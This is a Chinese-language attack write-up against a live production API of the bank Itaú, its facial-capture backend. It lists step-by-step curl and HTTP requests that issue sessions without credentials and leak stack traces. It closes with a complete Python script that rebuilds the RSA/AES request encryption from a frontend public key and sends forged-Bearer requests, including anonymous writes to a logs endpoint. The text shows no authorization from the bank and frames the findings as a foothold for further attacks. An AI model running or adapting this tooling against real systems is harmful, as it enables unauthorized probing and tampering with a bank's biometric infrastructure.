# Itaú charon/biofacw（facialwebcapture 人脸采集 BFF）协议复刻与未授权面

## 0. 结论

`https://apicd.cloud.itau.com.br/charon/biofacw` 是 `facialwebcapture.cloud.itau.com.br`
人脸采集前端的 BFF 入口。它把「加密」当作唯一安全边界：

1. **会话零认证签发**：仅带前端 JS 里硬编码的公开 `x-itau-apikey`，GET 根即返回
   `X-Charon-Session` 与 4 条会话绑定业务链接（facequality / session / logs / register）。
2. **加密协议可完整复刻**：`aes` 头 = base64(RSA-PKCS#1v1.5(16 位随机口令))，
   公钥就是前端主包里的那把 2048-bit 公钥；body = CryptoJS 兼容的
   `base64("Salted__" + salt8 + AES-256-CBC(json, key/iv = EVP_BytesToKey(MD5)))`。
3. **logs 端点不校验有效身份即接受写入**（200 空体，任意伪造 Bearer 均可）。
4. **异常响应回显完整堆栈**：内部异常类、代码行号、内部服务路径
   `/prod/customeriam-biofacesecgtw-bff-aws/v1/{register,facequality}`。

**影响边界**：全程不返回任何客户数据（余额/流水/PII 均无），register 与 facequality
被网关侧 403 拦下，故按 info-leak / low 记录。价值在于「协议 + 内部实现」泄露，
可作为后续打该业务链（如拿到有效 Authorization/下游鉴权差异）的起手面。

## 1. 前置条件

- 公网可达 `https://<CHARON_HOST>/charon/<biz>`；本机若有系统代理/代理池，
  `requests` 用 `trust_env=False`、`curl` 加 `--noproxy '*'`，否则代理页会造出假 200。
- 前端主包 JS（本例 `facialwebcapture.cloud.itau.com.br/main.*.js`）可匿名读取，
  从中 grep 出：RSA 公钥（SPKI/DER base64）、`aes` 头的构造、body 的加密方式。
- `python3` + `requests` + `cryptography`。

## 2. 指纹（先确认是 charon 网关，不是普通 API）

```
HTTP/2 200
server: web
x-charon-session: <uuid>
x-charon-session-ttl: 600
access-control-allow-origin: https://facialwebcapture.cloud.itau.com.br
access-control-expose-headers: X-Charon-Session, X-Charon-HRP, X-Content-Encoding, X-Charon-Error, X-Charon-Session-TTL
```

- 任意链接的 `GET` → `403 {"message": "Missing Authentication Token"}`（AWS API Gateway 层）。
- `OPTIONS` → 200，`access-control-allow-methods: POST`，
  `access-control-allow-headers: x-itau-apikey, content-type, x-charon-session, aes, authorization`
  —— 这一条直接给出该 BFF 的自定义头契约。
- 不带 apikey 的根请求 → `401 {"message": "An error occurred"}`；
  部分 charon 业务链（非 biofacw）根路径会 301。

## 3. 复现步骤

### 步骤 1：零凭据取会话（200 + 4 条链接）

```bash
curl -sS --noproxy '*' -D hdr.txt \
  "https://apicd.cloud.itau.com.br/charon/biofacw" \
  -H 'x-itau-apikey: <FRONTEND_PUBLIC_APIKEY>' \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json'
```

回显（实测）：

```
x-charon-session: 25fbd439-...
x-charon-session-ttl: 600

{"_links": {
  "facequality": {"href": ".../charon/biofacw/8ae707b28c781b0b"},
  "session":     {"href": ".../charon/biofacw/11b5065495f6ece6"},
  "logs":        {"href": ".../charon/biofacw/23139191376b30bf"},
  "register":    {"href": ".../charon/biofacw/8c94783c5cdaca00"}
}}
```

### 步骤 2：不带 `aes` 头 → 泄露内部异常类与代码行（400）

```http
POST /charon/biofacw/11b5065495f6ece6 HTTP/1.1
Host: apicd.cloud.itau.com.br
X-Charon-Session: 25fbd439-...
Content-Type: application/json
Accept: application/json

{}
```

回显（节选，实测 400 / 10159B）：

```
"message": "missing AES header",
"errors": ["stack trace: bio.core.cw.bff.domain.exception.MissingAesHeaderException: missing AES header
  at bio.core.cw.bff.config.security.SecurityConverter.readInternal(SecurityConverter.kt:30)
  at org.springframework.http.converter.AbstractHttpMessageConverter.read(...)
```

### 步骤 3：`aes` 头放垃圾 → 证明它是 RSA 包裹的 AES 口令（500）

```
aes: junkkey
```

```
"message": "Padding error in decryption",
"errors": ["stack trace: javax.crypto.BadPaddingException: Padding error in decryption
  at ...RSACipher.doFinal(RSACipher.java:388)
  at bio.core.cw.bff.service.crypt.RsaCryptService.decrypt(RsaCryptService.kt:47)
  at bio.core.cw.bff.config.security.SecurityConverter.readInternal(SecurityConverter.kt:33)
```

到这一步即可确认：`aes` 头解出来的是「AES 口令」（对称密钥材料），
而不是密钥本身；前端泄露的 2048-bit 公钥是线上有效密钥。

### 步骤 4：用前端公钥复刻协议

- 口令：16 位随机字母数字。
- `aes` 头：`base64(RSA_PKCS1v15_encrypt(passphrase))`。
- body：`base64(b"Salted__" + salt8 + AES-256-CBC_PKCS7(json))`，
  key = 32B、iv = 16B，均由 `EVP_BytesToKey(MD5, passphrase, salt)` 派生
  （CryptoJS 默认 OpenSSL 兼容格式，salt 8 字节、前缀 `Salted__`）。
- 其余头：`X-Charon-Session`、`x-itau-flowID`、`x-itau-correlationID`（随机即可）、
  `Authorization`（伪造 Bearer 即可，见下）。

回显：

| 端点 | 状态 | 体 | 含义 |
|---|---|---|---|
| session | 404 | `{"message":"CW_ERRO_CREATE_SESSION_HTTP_404"}` | 协议被服务端正确解密，进入下游 captureKey 查询逻辑 |
| logs | 200 | 空 | 未校验有效身份即接受写入 |
| register | 403 | `{"path":"/prod/customeriam-biofacesecgtw-bff-aws/v1/register","error":"Forbidden","message":"Access Denied","status":403}` | 网关拦截 + 内部服务路径泄露 |
| facequality | 403 | 同上，path 为 `/v1/facequality` | 同上 |

### 步骤 5：判据（缺一不可）

1. 响应带 `X-Charon-Session` 且体里 `_links` 有 4 条会话绑定随机路径 → 会话零认证签发；
2. 400 体里出现 `bio.core.cw.bff.domain.exception.*` + `*.kt:NN` → 内部异常类/代码行泄露；
3. 500 体里出现 `RsaCryptService.decrypt` → `aes` 头语义（RSA 包裹 AES 口令）确认；
4. 正确加密后 session 返回 `CW_ERRO_CREATE_SESSION_HTTP_404`（而不是 400/500）→ 协议复刻成功；
5. 403 体里出现 `"path": "/prod/<内部服务名>/v1/<接口>"` → 内部服务路径泄露。

## 4. 常见失败原因

- **400 missing AES header**：忘了带 `aes` 头，或头名大小写/空格不对（实测头名就是小写 `aes`）。
- **500 BadPaddingException**：`aes` 头不是「RSA 包裹的 16 位口令」，常见错法是把 AES key 直接 base64；
  公钥用错（换成了别的环境的 key）也会这样。
- **400/500 解出来是乱码或 JSON 解析失败**：KDF 用错。CryptoJS 用的是
  `EVP_BytesToKey(MD5)` + `Salted__` 前缀 + PKCS7，不是固定 key/iv，也不是 PBKDF2。
- **403 Access Denied**：那是网关作者层拦的，不代表「路径遍历成功」或「接口不存在」；
  它的响应体本身就是我们要拿的内部路径证据。
- **404 但消息不是 `CW_ERRO_CREATE_SESSION_HTTP_404`**：通常是 session 过期（TTL 60–600s）
  或换了会话（href 与 `X-Charon-Session` 绑定，跨会话复用必然失败）。
- **401 {"message":"An error occurred"}**：缺 `x-itau-apikey`。这个值是前端公开的，不是凭据。
- **拿到代理页/CF 错误页的假 200**：全链路 `trust_env=False` / `--noproxy '*'`。

## 5. 边界（不要再往上写成数据越权）

- logs 的 200 只是「日志写入被接受」，body 是我们自己构造的 opaque 记录，
  没有回显受控内容，不构成存储型注入或数据读取。
- register / facequality 被网关 403，未进入业务逻辑；不要拿真实证件/人脸材料去打，
  本面到此为止只证明协议与实现泄露。
- 全流程未取得任何客户 ID、余额、流水、PII。

## 6. 复现脚本

```python
#!/usr/bin/env python3
# charon_biofacw.py —— charon 人脸采集 BFF 协议复刻与未授权面探测
# 依赖: pip install requests cryptography
import os, json, base64, random, string, hashlib, uuid
import requests
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

CHARON = "https://apicd.cloud.itau.com.br/charon/biofacw"
ORIGIN = "https://facialwebcapture.cloud.itau.com.br"
APIKEY = "<FRONTEND_PUBLIC_APIKEY>"   # 前端 JS 内的公开值，非凭据

# 前端 facialwebcapture 主包 JS 内硬编码的 RSA-2048 公钥（SPKI/DER base64）
PUB_B64 = ("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA5OE51RONA9/3krgwit97M9/MAVKnL5fl"
           "JrviAIh02VsPJM2AJ5gX9w/jLgB2RgawpsK0xRSF+ZIS8oTDm36shZJI6cfoR3E1vqlDi68k3ffP"
           "TmQ7UQ6tknV/xMAEFK9WMwQcbho8VaBU73E++Vxr8MooApw7yM6+IyrShAYu0hNY9CabV8s87Q3x"
           "qCHmAqucn8qUO3in/lHlm6VVDnbpODJrkqS5TDv+gHDEPGI5wL1CUhUmI6C6YmH902bzf4nqC653"
           "85VNCUFW46VgS8jYfF87efLjtORjDZWBZM/KNToMqC3OscN7uCnvk3Y83tmnPttKyHqrxixBqYaA"
           "NsWJFwIDAQAB")
K = serialization.load_der_public_key(base64.b64decode(PUB_B64))

def evp_bytes_to_key(pw: bytes, salt: bytes, kl=32, il=16):
    """OpenSSL / CryptoJS 默认 KDF（MD5 迭代）"""
    d, prev = b"", b""
    while len(d) < kl + il:
        prev = hashlib.md5(prev + pw + salt).digest()
        d += prev
    return d[:kl], d[kl:kl + il]

def aes_enc(plaintext: str, pw: str) -> str:
    salt = os.urandom(8)
    key, iv = evp_bytes_to_key(pw.encode(), salt)
    data = plaintext.encode()
    pad = 16 - len(data) % 16
    data += bytes([pad]) * pad
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return base64.b64encode(b"Salted__" + salt + e.update(data) + e.finalize()).decode()

def rsa_enc(pw: str) -> str:
    return base64.b64encode(K.encrypt(pw.encode(), padding.PKCS1v15())).decode()

def build(obj) -> tuple[str, str]:
    pw = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    return aes_enc(json.dumps(obj, separators=(",", ":")), pw), rsa_enc(pw)

S = requests.Session()
S.trust_env = False                      # 关键：绕开本机代理，避免假 200
S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0",
                  "Origin": ORIGIN, "Referer": ORIGIN + "/"})

def new_session():
    r = S.get(CHARON, timeout=30, headers={
        "x-itau-apikey": APIKEY,
        "Content-Type": "application/json",
        "Accept": "application/json"})
    sess = r.headers.get("x-charon-session")
    links = (r.json().get("_links") or {}) if r.status_code == 200 else {}
    print(f"[+] root {r.status_code} session={sess} ttl={r.headers.get('x-charon-session-ttl')}")
    return sess, links

def post(url, obj, sess, bearer=None, extra=None, tag=""):
    body, aes = build(obj)
    flow = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(6))
    h = {"x-itau-apikey": APIKEY,
         "Content-Type": "application/json",
         "Accept": "application/json",
         "X-Charon-Session": sess,
         "x-itau-flowID": flow,
         "x-itau-correlationID": str(uuid.uuid4()),
         "aes": aes}
    if bearer is not None:
        h["Authorization"] = bearer if bearer.startswith("Bearer ") else "Bearer " + bearer
    if extra:
        h.update(extra)
    r = S.post(url, data=body, headers=h, timeout=30)
    print(f"[{tag or url.rsplit('/',1)[-1]}] {r.status_code} len={len(r.text)} :: {r.text[:300]!r}")
    return r

if __name__ == "__main__":
    sess, links = new_session()
    if not links:
        raise SystemExit("[-] 会话未签发，先确认 apikey/主机/代理")
    # 1) 无 aes 头 -> 内部异常类
    S.post(links["session"]["href"], data="{}", timeout=20, headers={
        "x-itau-apikey": APIKEY, "X-Charon-Session": sess,
        "Content-Type": "application/json", "Accept": "application/json"})
    # 2) 协议复刻
    post(links["session"]["href"], {"captureKey": str(uuid.uuid4())}, sess,
         bearer="undefined", tag="session")
    # 3) 匿名写 logs
    post(links["logs"]["href"],
         {"nom_titulo": "probe", "mensagem": "probe", "chave_captura": "k"},
         sess, bearer="x", tag="logs")
    # 4) 内部路径泄露
    post(links["register"]["href"],
         {"captureKey": "00000000-0000-0000-0000-000000000000",
          "documentos_cliente": {"documento": "00000000000"}},
         sess, bearer="x", tag="register")
    post(links["facequality"]["href"], {}, sess, bearer="x", tag="facequality")
```